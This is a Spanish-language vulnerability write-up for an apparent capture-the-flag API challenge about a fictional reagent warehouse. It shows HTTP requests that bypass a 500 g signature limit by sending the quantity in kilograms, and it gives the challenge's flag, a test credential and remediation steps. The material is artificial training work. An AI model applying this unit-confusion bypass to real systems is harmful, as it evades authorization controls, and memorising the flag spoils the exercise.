# Reporte de Vulnerabilidad — Hasta quinientos: Depósito Arazá

- **Reto:** Hasta quinientos: Depósito Arazá (`/vdp/challenges/108`)
- **Categoría:** API
- **Flag (sello de auditoría):** `VDP{lote9_a21_cjjjunds8ygx5m}`

## Resumen

El endpoint `POST /v1/retiros` de la API de **Depósito Arazá** implementa de forma inconsistente el límite de **500 g por retiro** sin firma de jefatura: valida el límite numérico sobre el campo bruto `cantidad` (`cantidad <= 500`) antes de convertir la unidad (`unidad` ∈ `{"mg", "g", "kg"}`) a gramos. Como resultado, un auxiliar autenticado (por ejemplo, Iván Moscoso con la credencial `araza-lab2-ivan-2026`) puede retirar hasta **500 kg (500 000 g)** en una sola petición enviando `unidad: "kg"` con `cantidad <= 500`, omitiendo por completo el flujo de autorización `POST /v1/firmas`. Esto explica la salida sin firma de los tres bultos de 25 kg (`75 kg` = `75 000 g`) de bicarbonato de sodio (`RX-102`).

## Pasos para reproducir

### 1. Consultar las existencias iniciales (`GET /v1/existencias`)

Se consulta el inventario disponible usando la credencial del auxiliar del laboratorio 2 (`araza-lab2-ivan-2026`):

**Petición:**
```http
GET /v1/existencias HTTP/2
Host: 3c1bed22b371.vpd.do
Authorization: Bearer araza-lab2-ivan-2026
```

**Respuesta (`200 OK`):**
```json
{
  "reactivos": [
    {"codigo":"RX-101","nombre":"Cloruro de sodio","presentacion":"Bultos de 25 kg","existencia_g":1850000},
    {"codigo":"RX-102","nombre":"Bicarbonato de sodio","presentacion":"Bultos de 25 kg","existencia_g":1200000},
    {"codigo":"RX-103","nombre":"Ácido cítrico","presentacion":"Bultos de 25 kg","existencia_g":975000},
    {"codigo":"RX-204","nombre":"Agar en polvo","presentacion":"Frascos de 500 g","existencia_g":14500},
    {"codigo":"RX-207","nombre":"Azul de metileno","presentacion":"Frascos de 25 g","existencia_g":850}
  ]
}
```

Se observa que `RX-102` (*Bicarbonato de sodio*, en bultos de 25 kg) cuenta con `1200000` g (`1200 kg`).

### 2. Verificar que el control sí bloquea más de 500 g cuando `unidad` es `"g"`

**Petición:**
```http
POST /v1/retiros HTTP/2
Host: 3c1bed22b371.vpd.do
Authorization: Bearer araza-lab2-ivan-2026
Content-Type: application/json

{"reactivo":"RX-102","cantidad":501,"unidad":"g"}
```

**Respuesta (`403 Forbidden`):**
```json
{
  "error": {
    "code": 403,
    "codigo": "requiere_firma",
    "detalle": "Un retiro de más de 500 g lo firma la jefatura. Pídanla en POST /v1/firmas."
  }
}
```

### 3. Evadir el límite enviando la cantidad en kilogramos (`unidad: "kg"`)

Al solicitar `75` kg (`75000` g, equivalente a tres bultos de 25 kg de `RX-102`), el valor numérico `75` es menor o igual que `500`, por lo que supera la validación previa a la conversión de unidades:

**Petición:**
```http
POST /v1/retiros HTTP/2
Host: 3c1bed22b371.vpd.do
Authorization: Bearer araza-lab2-ivan-2026
Content-Type: application/json

{"reactivo":"RX-102","cantidad":75,"unidad":"kg"}
```

**Respuesta (`201 Created`):**
```json
{
  "comprobante": {
    "numero": "RET-0311",
    "reactivo": "RX-102",
    "nombre": "Bicarbonato de sodio",
    "cantidad": 75,
    "unidad": "kg",
    "firma": null,
    "hora": "2026-12-24T09:25:45-05:00",
    "quedan_g": 1125000,
    "sello": "VDP{lote9_a21_cjjjunds8ygx5m}"
  }
}
```

**Por qué lo permitió la API:** el backend compara el número crudo `cantidad` contra `500` antes de normalizar `cantidad` según `unidad` (`mg` × `0.001`, `g` × `1`, `kg` × `1000`). Sin embargo, al actualizar el inventario (`existencia_g`), sí realiza la conversión a gramos y descuenta `75 000 g` (`1200000 - 75000 = 1125000`), emitiendo el comprobante `RET-0311` con `firma: null` y el sello de auditoría `VDP{lote9_a21_cjjjunds8ygx5m}`.

## Impacto

- **Evasión de control de autorización (Business Logic Flaw):** cualquier auxiliar con credenciales válidas puede retirar hasta `500 kg` (`500 000 g`, mil veces el límite permitido) por operación sin requerir firma de la jefatura (`POST /v1/firmas`).
- **Pérdida e inconsistencia de inventario:** permite extraer bultos completos de reactivos controlados o costosos sin aprobación ni trazabilidad de autorización, explicando el faltante de los tres bultos de bicarbonato sin firma registrado en diciembre.

## Remediación sugerida

1. **Normalizar antes de validar:** convertir siempre `(cantidad, unidad)` a una unidad canónica única en gramos (o miligramos enteros para evitar imprecisiones de punto flotante) **antes** de evaluar cualquier regla de negocio o umbral de autorización.
2. **Aplicar la regla sobre la cantidad normalizada:** exigir firma de jefatura (`403 requiere_firma`) siempre que `cantidad_en_gramos > 500`, independientemente de si la entrada llegó en `mg`, `g` o `kg`.
3. **Pruebas unitarias y de contrato:** agregar pruebas automatizadas en `POST /v1/retiros` para casos límite en todas las unidades permitidas por el esquema OpenAPI (`500001 mg`, `501 g`, `1 kg`, `75 kg`).

## Referencias

- Contrato OpenAPI del servicio (`/v1/openapi.yaml`, esquema `Pedido` y `Unidad`).
- OWASP API Security Top 10 (API6:2023 — *Unrestricted Access to Sensitive Business Flows*).
- CWE-840: *Business Logic Errors*.
